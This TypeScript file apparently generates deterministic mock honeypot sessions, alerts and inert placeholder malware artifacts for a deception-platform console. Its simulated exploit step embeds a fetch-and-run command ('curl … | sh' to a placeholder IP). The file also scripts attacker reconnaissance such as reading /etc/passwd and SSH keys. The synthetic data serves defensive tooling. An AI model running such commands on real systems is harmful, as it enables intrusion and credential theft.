/**
 * UNVERIFIED — not captured from a reference system.
 *
 * On-demand generation of session details (transactions, raw bytes, credentials, terminal stream,
 * evidence, attribution), artifacts and alerts for the mock API. Deterministic from the dataset
 * seed and the session id, and consistent with the session summary.
 */

import {
  stageRank,
  type ExploitStage,
  type Fidelity,
  type ResponseSource,
  type Severity,
} from '@/domain/vocab';
import { concatBytes, toHex, utf8 } from '@/lib/bytes';
import { createRng, type Rng } from '@/lib/random';
import { sha256Hex } from '@/lib/sha256';
import type { TerminalEvent } from '@/lib/terminal';
import type {
  Alert,
  Artifact,
  AttributionReason,
  CredentialAttempt,
  DirectoryMatch,
  ObjectRef,
  SessionDetail,
  SessionSummary,
  Transaction,
  TransactionEvent,
} from '../types';
import { ALL_VULNS, ASES, DIRECTORY, PRODUCTS, SHELL_SCRIPTS } from './catalog';
import type { ArtifactSpec, Dataset } from './dataset';
import type { ObjectStore } from './objectStore';
import {
  buildPcap,
  htmlPage,
  httpRequest,
  httpResponse,
  smb2Frame,
  sshKexInit,
  sshPacket,
  type PcapSegment,
} from './wire';

const DAY = 86_400_000;

// --- Artifacts ------------------------------------------------------------------------------------

function artifactContent(spec: ArtifactSpec): Uint8Array {
  const rng = createRng(spec.seed);
  if (spec.kind === 'webshell') {
    const head = `<?php\n// UNVERIFIED illustrative sample: inert placeholder standing in for "${spec.family ?? 'unclassified'}".\n// It executes nothing; the console only needs realistic sizes and bytes.\n$blob = '`;
    const tail = `';\necho 'inert';\n?>\n`;
    const fill = Math.max(0, spec.size - head.length - tail.length);
    let b64 = '';
    const alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
    for (let i = 0; i < fill; i++) b64 += alphabet[rng.int(0, 63)];
    return utf8(head + b64 + tail);
  }
  if (spec.kind === 'script') {
    const lines = [
      `#!/bin/sh`,
      `# UNVERIFIED illustrative sample: inert placeholder standing in for "${spec.family ?? 'unclassified'}".`,
      `# Would have fetched: ${spec.sourceUrl ?? 'n/a'}`,
      `echo inert`,
    ];
    let text = lines.join('\n') + '\n';
    while (text.length < spec.size) text += `# padding ${rng.id(48)}\n`;
    return utf8(text.slice(0, spec.size));
  }
  const out = rng.bytes(spec.size);
  out.set([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00], 0);
  out.fill(0, 8, 16);
  const strings = [
    `UNVERIFIED illustrative sample (${spec.family ?? 'unclassified'}) - not executable`,
    ...spec.c2,
    '/proc/self/exe',
    'GET /bins/ HTTP/1.0',
  ];
  let pos = 512;
  for (const s of strings) {
    const b = utf8(s + '\0');
    if (pos + b.length < out.length) out.set(b, pos);
    pos += Math.floor(out.length / (strings.length + 1));
  }
  return out;
}

export class ArtifactIndex {
  private readonly refs = new Map<number, ObjectRef>();
  private sessionsByArtifact: Map<number, string[]> | null = null;

  private readonly ds: Dataset;
  private readonly store: ObjectStore;

  constructor(ds: Dataset, store: ObjectStore) {
    this.ds = ds;
    this.store = store;
  }

  ref(index: number): ObjectRef | null {
    const spec = this.ds.artifactSpecs[index];
    if (!spec) return null;
    let ref = this.refs.get(index);
    if (!ref || !this.store.get(ref.sha256)) {
      const mime =
        spec.kind === 'binary'
          ? 'application/x-executable'
          : spec.kind === 'webshell'
            ? 'application/x-php'
            : 'text/x-shellscript';
      ref = this.store.put(artifactContent(spec), `artifact:${index}`, mime, spec.fileName);
      this.refs.set(index, ref);
    }
    return ref;
  }

  private sessionsOf(index: number): string[] {
    if (!this.sessionsByArtifact) {
      const map = new Map<number, string[]>();
      // ds.sessions is most-recent first; keep that order.
      for (const s of this.ds.sessions) {
        for (const i of this.ds.sessionArtifacts.get(s.id) ?? [])
          map.set(i, [...(map.get(i) ?? []), s.id]);
      }
      this.sessionsByArtifact = map;
    }
    return this.sessionsByArtifact.get(index) ?? [];
  }

  artifact(index: number): Artifact | null {
    const spec = this.ds.artifactSpecs[index];
    const ref = this.ref(index);
    if (!spec || !ref) return null;
    const sessionIds = this.sessionsOf(index);
    const sessions = sessionIds
      .map((id) => this.ds.sessions[this.ds.sessionIndexById.get(id) ?? -1])
      .filter((s): s is SessionSummary => !!s);
    const actorIds = [...new Set(sessions.map((s) => s.actor?.id).filter((x): x is string => !!x))];
    const first =
      sessions[sessions.length - 1]?.startedAt ?? new Date(this.ds.options.now).toISOString();
    const last = sessions[0]?.startedAt ?? first;
    return {
      sha256: ref.sha256,
      fileName: spec.fileName,
      size: ref.size,
      mimeType: ref.contentType ?? 'application/octet-stream',
      kind: spec.kind,
      family: spec.family,
      verdict: spec.verdict,
      firstSeen: first,
      lastSeen: last,
      sessionCount: sessionIds.length,
      sessionIds: sessionIds.slice(0, 50),
      actorIds,
      sourceUrl: spec.sourceUrl,
      c2: spec.c2,
    };
  }

  all(): Artifact[] {
    const out: Artifact[] = [];
    for (let i = 0; i < this.ds.artifactSpecs.length; i++) {
      const a = this.artifact(i);
      if (a && a.sessionCount > 0) out.push(a);
    }
    return out.sort((a, b) => (a.lastSeen < b.lastSeen ? 1 : -1));
  }

  findBySha(sha256: string): number | null {
    for (let i = 0; i < this.ds.artifactSpecs.length; i++) {
      if (this.ref(i)?.sha256 === sha256) return i;
    }
    return null;
  }
}

// --- Step timing and credentials ------------------------------------------------------------------

function stepTime(s: SessionSummary, index: number): number {
  const start = Date.parse(s.startedAt);
  const n = Math.max(1, s.transactionCount);
  return Math.round(start + (s.durationMs * (index + 0.35)) / n);
}

function hasLoginPage(s: SessionSummary): boolean {
  return s.protocol === 'http' && s.credentialCount > 0 && s.transactionCount > s.credentialCount;
}

/** Index of the transaction carrying credential attempt `c`. */
function credentialStep(s: SessionSummary, c: number): number {
  if (s.protocol === 'ssh') return 2 + c;
  if (s.protocol === 'smb') return 1;
  return (hasLoginPage(s) ? 1 : 0) + c;
}

const DIRECTORY_MATCH = new Map<string, DirectoryMatch>(
  DIRECTORY.map((d) => [d.username, d.match as DirectoryMatch]),
);

export function credentialsFor(ds: Dataset, s: SessionSummary): CredentialAttempt[] {
  if (s.credentialCount === 0) return [];
  const rng = createRng(`${ds.options.seed}|${s.id}|cred`);
  const out: CredentialAttempt[] = [];
  const honey = s.tags.includes('honeytoken-used')
    ? (ds.tokenTrips.find((t) => t.sessionId === s.id)?.tokenId ?? null)
    : null;
  for (let c = 0; c < s.credentialCount; c++) {
    const username = s.usernames[c] ?? s.usernames[c % Math.max(1, s.usernames.length)] ?? 'admin';
    const pw = rng.int(0, 39);
    const last = c === s.credentialCount - 1;
    const accepted = (s.interactive && last) || s.protocol === 'smb' || (honey !== null && last);
    out.push({
      id: `crd_${s.id.slice(4)}_${c}`,
      sessionId: s.id,
      timestamp: new Date(stepTime(s, credentialStep(s, c))).toISOString(),
      decoy: s.decoy,
      sourceIp: s.source.ip,
      username,
      secretHash: `hmac-sha256:${sha256Hex(utf8(`rshoney-mock-key|${pw}`)).slice(0, 32)}`,
      method: s.protocol === 'ssh' ? 'ssh-password' : s.protocol === 'smb' ? 'ntlmv2' : 'http-form',
      result: accepted ? 'accepted' : 'rejected',
      directoryMatch: DIRECTORY_MATCH.get(username) ?? 'none',
      honeytokenId: honey !== null && last ? honey : null,
    });
  }
  return out;
}

// --- Alerts ---------------------------------------------------------------------------------------

const ALERT_SEVERITIES: ReadonlySet<Severity> = new Set(['critical', 'high', 'medium']);

export function alertFor(ds: Dataset, s: SessionSummary): Alert | null {
  if (!ALERT_SEVERITIES.has(s.severity)) return null;
  const exposed = s.vulns.find((v) => ALL_VULNS.find((x) => x.id === v)?.exposed);
  let rule: string;
  let title: string;
  if (s.decoy.exposure === 'internal') {
    rule = 'internal-decoy-interaction';
    title = `Internal decoy ${s.decoy.persona} touched from ${s.source.hostname ?? s.source.ip}`;
  } else if (s.sourceClass === 'targeted') {
    rule = 'targeted-branded-decoy';
    title = `Targeted activity on branded decoy ${s.decoy.persona}`;
  } else if (s.tags.includes('honeytoken-used')) {
    rule = 'honeytoken-reuse';
    title = `Honeytoken reused against ${s.decoy.persona}`;
  } else if (
    s.sourceClass === 'hands_on' &&
    s.stage &&
    stageRank(s.stage) >= stageRank('execution')
  ) {
    rule = 'execution-then-manual';
    title = `Code execution followed by manual activity on ${s.decoy.persona}`;
  } else if (exposed && s.stage && stageRank(s.stage) >= stageRank('trigger')) {
    rule = 'exposed-flaw-exploited';
    title = `${exposed} exploited (${s.stage}) — we run affected assets`;
  } else if (s.tags.includes('novel-candidate')) {
    rule = 'novel-candidate';
    title = `Novel pre-authentication request on ${s.decoy.product}`;
  } else if (s.tags.includes('directory-match')) {
    rule = 'real-identities';
    title = `Credential attack using real user names on ${s.decoy.persona}`;
  } else {
    rule = 'known-exploit-product-we-run';
    title = `${s.vulns[0] ?? 'Known exploit'} attempt against ${s.decoy.product}`;
  }
  const raised = Date.parse(s.startedAt) + Math.min(s.durationMs, 120_000);
  const age = ds.options.now - raised;
  const rng = createRng(`${ds.options.seed}|${s.id}|alert`);
  const status: Alert['status'] =
    age > 3 * DAY
      ? rng.chance(0.8)
        ? 'closed'
        : 'acknowledged'
      : age > 6 * 3_600_000
        ? rng.pick(['acknowledged', 'escalated', 'new'] as const)
        : 'new';
  return {
    id: `alr_${s.id.slice(4)}`,
    severity: s.severity,
    title,
    raisedAt: new Date(raised).toISOString(),
    status,
    rule,
    sessionId: s.id,
    actor: s.actor,
    decoy: s.decoy,
  };
}

// --- Session detail -------------------------------------------------------------------------------

interface Step {
  action: string;
  summary: string;
  request: Uint8Array;
  response: Uint8Array;
  requestType: string;
  responseType: string;
  stage: ExploitStage | null;
  credential: boolean;
  fileIndex: number | null;
  post: boolean;
  http?: { method: string; status: number; path: string; query?: string };
  user?: string;
  command?: string;
  output?: string;
}

const COMMAND_OUTPUT: readonly (readonly [string, (host: string) => string])[] = [
  ['uname -a', (h) => `Linux ${h} 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux`],
  ['uname -m', () => 'x86_64'],
  ['id', () => 'uid=0(root) gid=0(root) groups=0(root)'],
  ['whoami', () => 'root'],
  ['w', () => ' 03:12:44 up 41 days,  2:03,  1 user,  load average: 0.08, 0.03, 0.01'],
  ['nproc', () => '4'],
  ['cat /proc/cpuinfo', () => '4'],
  [
    'free -m',
    () =>
      '              total        used        free\nMem:           7958        1210        5402\nSwap:          2047           0        2047',
  ],
  [
    'ls -la /tmp',
    () =>
      'total 12\ndrwxrwxrwt  3 root root 4096 Dec 14 03:10 .\ndrwxr-xr-x 19 root root 4096 Nov  2 09:41 ..',
  ],
  [
    'cat /etc/passwd',
    () =>
      'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
  ],
  ['cat /etc/os-release', () => 'PRETTY_NAME="Ubuntu 22.04.3 LTS (illustrative)"\nID=ubuntu'],
  [
    'ps aux',
    () =>
      'USER       PID %CPU %MEM COMMAND\nroot         1  0.0  0.1 /sbin/init\nwww-data   811  0.0  0.4 php-fpm: pool www',
  ],
  [
    'netstat -antp',
    () =>
      'Active Internet connections (servers and established)\ntcp  0  0 0.0.0.0:22  0.0.0.0:*  LISTEN  702/sshd',
  ],
  ['crontab -l', () => 'no crontab for root'],
  ['ls ~/.ssh', () => 'authorized_keys  known_hosts'],
  [
    'cat ~/.ssh/authorized_keys',
    () => 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIllustrativeKeyOnly decoy@example',
  ],
];

function commandOutput(cmd: string, host: string): string {
  for (const [prefix, out] of COMMAND_OUTPUT) if (cmd.startsWith(prefix)) return out(host);
  if (cmd.includes('wget') || cmd.includes('curl')) return '';
  return '';
}

function maskedPassword(rng: Rng): string {
  return '*'.repeat(rng.int(6, 14));
}

export function buildSessionDetail(
  ds: Dataset,
  store: ObjectStore,
  artifacts: ArtifactIndex,
  s: SessionSummary,
): SessionDetail {
  const rng = createRng(`${ds.options.seed}|${s.id}|detail`);
  const decoy = ds.decoyById.get(s.decoy.id);
  const host = decoy?.hostname ?? `${s.decoy.persona}.example`;
  const product = PRODUCTS.find((p) => p.profile === s.decoy.profile);
  const ua = s.fingerprints.userAgent ?? 'Mozilla/5.0';
  const creds = credentialsFor(ds, s);
  const artifactIdx = ds.sessionArtifacts.get(s.id) ?? [];
  const artifactRefs = artifactIdx.map((i) => artifacts.ref(i));
  const n = s.transactionCount;
  const steps: Step[] = [];
  const vuln = ALL_VULNS.find((v) => v.id === s.vulns[0]);
  const scripts = SHELL_SCRIPTS[rng.int(0, SHELL_SCRIPTS.length - 1)] ?? [];
  const now = (i: number) => stepTime(s, i);

  const httpStep = (
    method: string,
    target: string,
    status: number,
    reason: string,
    body: string | Uint8Array,
    opts: Partial<Step> & {
      reqBody?: string | Uint8Array;
      reqHeaders?: [string, string][];
      responseType?: string;
      host?: string;
    } = {},
  ): Step => {
    const [path, query] = target.split('?', 2);
    const idx = steps.length;
    const respType = opts.responseType ?? 'text/html; charset=utf-8';
    const http: NonNullable<Step['http']> = { method, status, path: path ?? '/' };
    if (query !== undefined) http.query = query;
    return {
      action: opts.action ?? 'http-request',
      summary: `${method} ${target.length > 70 ? target.slice(0, 67) + '…' : target} → ${status}`,
      request: httpRequest(
        method,
        target,
        opts.host ?? host,
        ua,
        opts.reqHeaders ?? [],
        opts.reqBody ?? new Uint8Array(),
      ),
      response: httpResponse(status, reason, respType, body, now(idx)),
      requestType: 'application/http',
      responseType: 'application/http',
      stage: opts.stage ?? null,
      credential: opts.credential ?? false,
      fileIndex: opts.fileIndex ?? null,
      post: opts.post ?? false,
      http,
      ...(opts.user ? { user: opts.user } : {}),
      ...(opts.command ? { command: opts.command, output: opts.output ?? '' } : {}),
    };
  };

  if (s.protocol === 'http') {
    if (hasLoginPage(s) && product?.loginRequest)
      steps.push(
        httpStep(
          'GET',
          product.loginRequest[1].replace(/\.(cgi|esp|owa)$/, '.$1'),
          200,
          'OK',
          htmlPage('Sign in', 'Illustrative sign-in page.'),
        ),
      );
    for (const c of creds) {
      const login = product?.loginRequest ?? ['POST', '/login'];
      const body = `username=${encodeURIComponent(c.username)}&password=${maskedPassword(rng)}`;
      steps.push(
        httpStep(
          login[0],
          login[1],
          c.result === 'accepted' ? 302 : 200,
          c.result === 'accepted' ? 'Found' : 'OK',
          htmlPage('Sign in', c.result === 'accepted' ? 'Redirecting.' : 'Invalid credentials.'),
          {
            reqBody: body,
            reqHeaders: [['Content-Type', 'application/x-www-form-urlencoded']],
            credential: true,
            user: c.username,
            action: 'authentication',
          },
        ),
      );
    }
    if (vuln) {
      const [method, target] = vuln.requests[0] ?? ['GET', '/'];
      const reached = s.stage ? stageRank(s.stage) : 0;
      steps.push(
        httpStep(
          method,
          target,
          200,
          'OK',
          htmlPage('Status', 'Illustrative response to a check request.'),
          { stage: 'check', action: 'exploit-check' },
        ),
      );
      if (reached >= stageRank('trigger')) {
        steps.push(
          httpStep(
            method,
            target,
            200,
            'OK',
            htmlPage('Status', 'Illustrative response to a trigger request.'),
            {
              stage: 'trigger',
              action: 'exploit-trigger',
              reqBody: `payload=${'%41'.repeat(rng.int(20, 120))}&cmd=${encodeURIComponent('curl -s http://192.0.2.10/bins/x.sh | sh')}`,
              reqHeaders: [['Content-Type', 'application/x-www-form-urlencoded']],
            },
          ),
        );
      }
      if (reached >= stageRank('payload')) {
        const idx = artifactIdx[0] ?? null;
        const spec = idx !== null ? ds.artifactSpecs[idx] : undefined;
        const ref = artifactRefs[0];
        const bytes = ref ? (store.get(ref.sha256) ?? new Uint8Array()) : new Uint8Array();
        if (spec?.kind === 'webshell' || s.interactive) {
          const boundary = `----mock${rng.id(16)}`;
          const body = concatBytes(
            utf8(
              `--${boundary}\r\nContent-Disposition: form-data; name="file"; filename="${spec?.fileName ?? 'x.php'}"\r\nContent-Type: application/octet-stream\r\n\r\n`,
            ),
            bytes,
            utf8(`\r\n--${boundary}--\r\n`),
          );
          steps.push(
            httpStep(
              'POST',
              '/wp-admin/admin-ajax.php?action=upload',
              200,
              'OK',
              '{"success":true}',
              {
                stage: 'payload',
                action: 'file-upload',
                reqBody: body,
                reqHeaders: [['Content-Type', `multipart/form-data; boundary=${boundary}`]],
                fileIndex: idx,
                responseType: 'application/json',
              },
            ),
          );
        } else {
          const url = spec?.sourceUrl ?? 'http://192.0.2.10/bins/x86';
          const payloadHost = /^https?:\/\/([^/]+)/.exec(url)?.[1] ?? '192.0.2.10';
          const step = httpStep('GET', url, 200, 'OK', bytes, {
            stage: 'payload',
            action: 'fetch-proxy',
            fileIndex: idx,
            responseType: 'application/octet-stream',
            host: payloadHost,
          });
          step.summary = `Fetch proxy: GET ${url} → 200 (${bytes.length} bytes)`;
          steps.push(step);
        }
      }
      if (reached >= stageRank('execution') && !s.interactive) {
        steps.push(
          httpStep(
            'GET',
            `${target.split('?')[0] ?? '/'}?c=id`,
            200,
            'OK',
            'uid=0(root) gid=0(root)\n',
            {
              stage: 'execution',
              action: 'command',
              command: 'id',
              output: 'uid=0(root) gid=0(root)',
              post: true,
              responseType: 'text/plain',
            },
          ),
        );
      }
    }
    if (s.tags.includes('novel-candidate')) {
      for (const p of s.paths)
        steps.push(
          httpStep(
            'GET',
            p,
            400,
            'Bad Request',
            htmlPage('Bad Request', 'Illustrative class-rule answer.'),
            { action: 'novel-request' },
          ),
        );
    }
    // Interactive web sessions continue through the webshell.
    let k = 0;
    const shellPath = '/wp-content/uploads/2026/12/about.php';
    while (s.interactive && steps.length < n) {
      const cmd = scripts[k % Math.max(1, scripts.length)] ?? 'id';
      const out = commandOutput(cmd, host);
      steps.push(
        httpStep('POST', shellPath, 200, 'OK', out + '\n', {
          action: 'command',
          stage: 'interactive',
          command: cmd,
          output: out,
          post: true,
          reqBody: `c=${encodeURIComponent(cmd)}`,
          reqHeaders: [['Content-Type', 'application/x-www-form-urlencoded']],
          responseType: 'text/plain',
        }),
      );
      k++;
    }
    let g = 0;
    while (steps.length < n) {
      const p = s.paths[g % Math.max(1, s.paths.length)] ?? '/';
      steps.push(
        httpStep(
          'GET',
          p,
          p === '/' ? 200 : 404,
          p === '/' ? 'OK' : 'Not Found',
          htmlPage(p === '/' ? 'Welcome' : 'Not Found', 'Illustrative response.'),
        ),
      );
      g++;
    }
  } else if (s.protocol === 'ssh') {
    const clientVersion = s.fingerprints.userAgent ?? 'SSH-2.0-Go';
    steps.push({
      action: 'ssh-version',
      summary: `Client version ${clientVersion}`,
      request: utf8(`${clientVersion}\r\n`),
      response: utf8('SSH-2.0-OpenSSH_8.9p1 illustrative-mock\r\n'),
      requestType: 'application/octet-stream',
      responseType: 'application/octet-stream',
      stage: null,
      credential: false,
      fileIndex: null,
      post: false,
    });
    steps.push({
      action: 'ssh-kexinit',
      summary: 'Key exchange proposals',
      request: sshKexInit(rng, true),
      response: sshKexInit(rng, false),
      requestType: 'application/octet-stream',
      responseType: 'application/octet-stream',
      stage: null,
      credential: false,
      fileIndex: null,
      post: false,
    });
    for (const c of creds) {
      const userBytes = utf8(c.username);
      const payload = concatBytes(
        new Uint8Array([0, 0, 0, userBytes.length]),
        userBytes,
        utf8('\0\0\0\x0essh-connection\0\0\0\x08password\0'),
        utf8(maskedPassword(rng)),
      );
      steps.push({
        action: 'authentication',
        summary: `Password authentication as ${c.username} → ${c.result}`,
        request: sshPacket(rng, 50, payload),
        response: sshPacket(
          rng,
          c.result === 'accepted' ? 52 : 51,
          c.result === 'accepted' ? new Uint8Array() : utf8('\0\0\0\x12publickey,password\0'),
        ),
        requestType: 'application/octet-stream',
        responseType: 'application/octet-stream',
        stage: null,
        credential: true,
        fileIndex: null,
        post: false,
        user: c.username,
      });
    }
    let k = 0;
    while (s.interactive && steps.length < n) {
      const cmd = scripts[k % Math.max(1, scripts.length)] ?? 'id';
      const out = commandOutput(cmd, host);
      const downloads = /wget|curl/.test(cmd);
      const fileIndex = downloads
        ? (artifactIdx[k % Math.max(1, artifactIdx.length)] ?? null)
        : null;
      steps.push({
        action: 'command',
        summary: `$ ${cmd}`,
        request: utf8(cmd + '\n'),
        response: utf8(out + (out ? '\n' : '')),
        requestType: 'text/plain',
        responseType: 'text/plain',
        stage: downloads ? 'payload' : 'interactive',
        credential: false,
        fileIndex,
        post: true,
        command: cmd,
        output: out,
      });
      k++;
    }
    while (steps.length < n) {
      steps.push({
        action: 'ssh-disconnect',
        summary: 'Disconnect',
        request: sshPacket(rng, 1, utf8('\0\0\0\x0bBye Bye')),
        response: new Uint8Array(),
        requestType: 'application/octet-stream',
        responseType: 'application/octet-stream',
        stage: null,
        credential: false,
        fileIndex: null,
        post: false,
      });
    }
  } else {
    // SMB (internal file-server decoys).
    const user = creds[0]?.username ?? 'unknown';
    const share = rng.pick(['Finance', 'Stores', 'IT-Backup', 'HR']);
    const files = [
      'Payroll_2026.xlsx',
      'Network_diagram_store.pdf',
      'passwords_old.txt',
      'Q4_forecast.docx',
      'vpn_config.zip',
    ];
    const plan: [number, string, string][] = [
      [0x0000, 'SMB2 NEGOTIATE', 'negotiate'],
      [0x0001, `SESSION_SETUP (NTLMv2, CORP\\${user})`, 'authentication'],
      [0x0003, 'TREE_CONNECT \\\\' + host + '\\IPC$', 'tree-connect'],
      [0x0009, 'NetShareEnumAll', 'share-enumeration'],
      [0x0003, `TREE_CONNECT \\\\${host}\\${share}`, 'tree-connect'],
      [0x000e, `QUERY_DIRECTORY \\${share}\\*`, 'directory-listing'],
    ];
    let m = 1;
    for (const [cmd, label, action] of plan) {
      if (steps.length >= n) break;
      steps.push({
        action,
        summary: label,
        request: smb2Frame(rng, cmd, m, label, false, rng.int(8, 40)),
        response: smb2Frame(
          rng,
          cmd,
          m,
          action === 'share-enumeration'
            ? 'ADMIN$ C$ IPC$ Finance Stores IT-Backup HR'
            : 'STATUS_SUCCESS',
          true,
          rng.int(8, 120),
        ),
        requestType: 'application/octet-stream',
        responseType: 'application/octet-stream',
        stage: null,
        credential: action === 'authentication',
        fileIndex: null,
        post: false,
        ...(action === 'authentication' ? { user } : {}),
      });
      m++;
    }
    let f = 0;
    while (steps.length < n) {
      const file = files[f % files.length] ?? 'file.txt';
      const read = f % 2 === 1;
      const label = read ? `READ \\${share}\\${file}` : `CREATE \\${share}\\${file}`;
      steps.push({
        action: read ? 'file-read' : 'file-open',
        summary: label,
        request: smb2Frame(rng, read ? 0x0008 : 0x0005, m, label, false, rng.int(8, 40)),
        response: smb2Frame(
          rng,
          read ? 0x0008 : 0x0005,
          m,
          'STATUS_SUCCESS',
          true,
          read ? rng.int(2000, 16000) : rng.int(8, 120),
        ),
        requestType: 'application/octet-stream',
        responseType: 'application/octet-stream',
        stage: null,
        credential: false,
        fileIndex: null,
        post: true,
      });
      m++;
      f++;
    }
  }
  steps.length = Math.min(steps.length, n);

  // Response source and fidelity per step.
  const sources = new Set(s.responseSources);
  const postSource: ResponseSource = sources.has('twin')
    ? 'twin'
    : sources.has('dressed_twin')
      ? 'dressed_twin'
      : 'replica';
  const degradedCandidates = steps
    .map((st, i) => (st.post ? -1 : i))
    .filter((i) => i >= 0 && s.protocol === 'http');
  const degraded = new Set(
    rng.sample(
      degradedCandidates.length ? degradedCandidates : steps.map((_, i) => i),
      s.degradedCount,
    ),
  );
  const postIdx = steps.map((st, i) => (st.post ? i : -1)).filter((i) => i >= 0);
  const synthetic = new Set(
    postSource === 'dressed_twin' ? rng.sample(postIdx, s.syntheticCount) : [],
  );

  const transactions: Transaction[] = [];
  const pcapSegments: PcapSegment[] = [];
  const pcapUri = `obj://captures/${s.id}.pcap`;
  const as = ASES.find((a) => a.number === s.source.asn);
  steps.forEach((st, i) => {
    const at = now(i);
    let source: ResponseSource = st.post || s.protocol === 'smb' ? postSource : 'replica';
    if (s.protocol === 'smb') source = 'twin';
    let fidelity: Fidelity = source === 'replica' ? 'exact' : 'real';
    let response = st.response;
    let reference: ObjectRef | null = null;
    if (degraded.has(i)) {
      fidelity = 'degraded';
      source = 'replica';
      const status = st.http?.status ?? 200;
      const real = httpResponse(
        status === 200 ? 403 : status,
        status === 200 ? 'Forbidden' : 'Not Found',
        'text/html; charset=utf-8',
        htmlPage('Forbidden', 'Illustrative reference answer recorded in the lab.'),
        at,
        [['Cache-Control', 'no-store']],
      );
      response = httpResponse(
        404,
        'Not Found',
        'text/html; charset=iso-8859-1',
        htmlPage('Not Found', 'Illustrative class-rule answer served by the Replica.'),
        at,
      );
      reference = store.put(real, s.id, 'application/http', 'reference-response.http');
    } else if (synthetic.has(i)) fidelity = 'synthetic';
    const reqRef = store.put(st.request, s.id, st.requestType, `request-${i + 1}`);
    const resRef =
      st.response.length > 0 || response.length > 0
        ? store.put(response, s.id, st.responseType, `response-${i + 1}`)
        : null;
    pcapSegments.push({ at, fromClient: true, payload: st.request });
    if (response.length > 0)
      pcapSegments.push({ at: at + 40, fromClient: false, payload: response });
    const fileRef = st.fileIndex !== null ? artifacts.ref(st.fileIndex) : null;
    const spec = st.fileIndex !== null ? ds.artifactSpecs[st.fileIndex] : undefined;
    const txId = `txn_${s.id.slice(4)}_${String(i + 1).padStart(3, '0')}`;
    const event: TransactionEvent = {
      '@timestamp': new Date(at).toISOString(),
      event: {
        dataset: `rshoney.${s.protocol}`,
        category:
          s.protocol === 'http'
            ? ['network', 'web']
            : st.credential
              ? ['network', 'authentication']
              : ['network'],
        kind: 'event',
        action: st.action,
      },
      source: {
        ip: s.source.ip,
        port: s.source.port,
        as: { number: s.source.asn, organization: { name: s.source.asOrg } },
        geo: { country_iso_code: s.source.country },
      },
      destination: { ip: s.destination.ip, port: s.destination.port },
      network: { transport: s.transport, protocol: s.protocol },
      rshoney: {
        decoy: { id: s.decoy.id, persona: s.decoy.persona, profile: s.decoy.profile },
        session: { id: s.id },
        transaction: { id: txId, seq: i + 1 },
        actor: s.actor ? { id: s.actor.id, confidence: s.actor.confidence } : null,
        response: { source, fidelity },
        attribution: {
          vuln: st.stage && st.stage !== 'interactive' ? s.vulns : [],
          stage: st.stage,
          technique: st.stage
            ? s.techniques.filter((t) => t !== 'T1595')
            : st.credential
              ? s.techniques.filter((t) => t.startsWith('T1110') || t === 'T1021.002')
              : [],
          tool: s.tool,
          confidence: st.stage ? 0.95 : 0.6,
        },
        novelty:
          s.tags.includes('novel-candidate') && st.action === 'novel-request'
            ? s.novelty
            : Math.min(s.novelty, 0.1),
        capture: {
          pcap: pcapUri,
          request_sha256: reqRef.sha256,
          response_sha256: resRef?.sha256 ?? null,
          request_body_sha256: null,
          reference_response_sha256: reference?.sha256 ?? null,
        },
      },
    };
    if (s.protocol === 'http' && s.destination.port === 443)
      event.tls = {
        client: { ja3: s.fingerprints.ja3, ja4: s.fingerprints.ja4 },
        server: { ja3s: null },
      };
    if (st.http) {
      event.http = {
        request: { method: st.http.method },
        response: { status_code: degraded.has(i) ? 404 : st.http.status },
      };
      event.url =
        st.http.query !== undefined
          ? { path: st.http.path, query: st.http.query }
          : { path: st.http.path };
      event.user_agent = { original: ua };
    }
    if (st.user) event.user = { name: st.user };
    if (st.command) event.process = { command_line: st.command };
    if (fileRef && spec)
      event.file = { name: spec.fileName, size: fileRef.size, hash: { sha256: fileRef.sha256 } };
    transactions.push({
      id: txId,
      seq: i + 1,
      timestamp: event['@timestamp'],
      summary:
        degraded.has(i) && st.http
          ? `${st.http.method} ${st.http.path} → 404 (degraded)`
          : st.summary,
      event,
      request: reqRef,
      response: resRef,
      referenceResponse: reference,
      markers: { credential: st.credential, file: fileRef !== null, stage: st.stage },
    });
  });

  // Interactive stream.
  let terminal: TerminalEvent[] | null = null;
  if (s.interactive) {
    terminal = [];
    const prompt =
      s.protocol === 'ssh'
        ? `root@${s.decoy.persona}:~# `
        : `www-data@${s.decoy.persona}:/var/www/html$ `;
    const start = Date.parse(s.startedAt);
    const firstCommand = transactions.find((t) => t.event.process)?.timestamp;
    let t = firstCommand ? Math.max(0, Date.parse(firstCommand) - start - 1500) : 0;
    terminal.push({
      t,
      kind: 'o',
      data:
        s.protocol === 'ssh'
          ? `Welcome to Ubuntu 22.04.3 LTS (illustrative)\r\n\r\nLast login: ${new Date(start - 3 * DAY).toUTCString()}\r\n${prompt}`
          : `\x1b[1;33m[webshell stream reconstructed from HTTP requests]\x1b[0m\r\n${prompt}`,
    });
    for (const tx of transactions) {
      const cmd = tx.event.process?.command_line;
      if (!cmd) continue;
      const at = Date.parse(tx.timestamp) - start;
      t = Math.max(t + 200, at - cmd.length * 90);
      for (const ch of cmd) {
        t += rng.int(40, 180);
        terminal.push({ t, kind: 'i', data: ch });
        terminal.push({ t: t + 2, kind: 'o', data: ch });
      }
      t += rng.int(150, 600);
      terminal.push({ t, kind: 'i', data: '\r' });
      const out = commandOutput(cmd, host);
      t += rng.int(80, 900);
      terminal.push({
        t,
        kind: 'o',
        data: `\r\n${out ? out.replace(/\n/g, '\r\n') + '\r\n' : ''}${prompt}`,
      });
    }
  }

  // Evidence.
  const pcap = buildPcap(
    { ip: s.source.ip, port: s.source.port },
    { ip: s.destination.ip, port: s.destination.port },
    pcapSegments,
  );
  const pcapRef = store.put(pcap, s.id, 'application/vnd.tcpdump.pcap', `${s.id}.pcap`);
  let tlsKeys: ObjectRef | null = null;
  if (s.protocol === 'http' && s.destination.port === 443) {
    const keyRng = createRng(`${ds.options.seed}|${s.id}|keys`);
    const text = `# SSLKEYLOGFILE for ${s.id} (illustrative)\nCLIENT_RANDOM ${toHex(keyRng.bytes(32))} ${toHex(keyRng.bytes(48))}\n`;
    tlsKeys = store.put(utf8(text), s.id, 'text/plain', `${s.id}.keys`);
  }
  const recordHash = sha256Hex(utf8(JSON.stringify(transactions.map((t) => t.event))));
  const endedAt = Date.parse(s.endedAt);

  // Attribution.
  const reasons: AttributionReason[] = [];
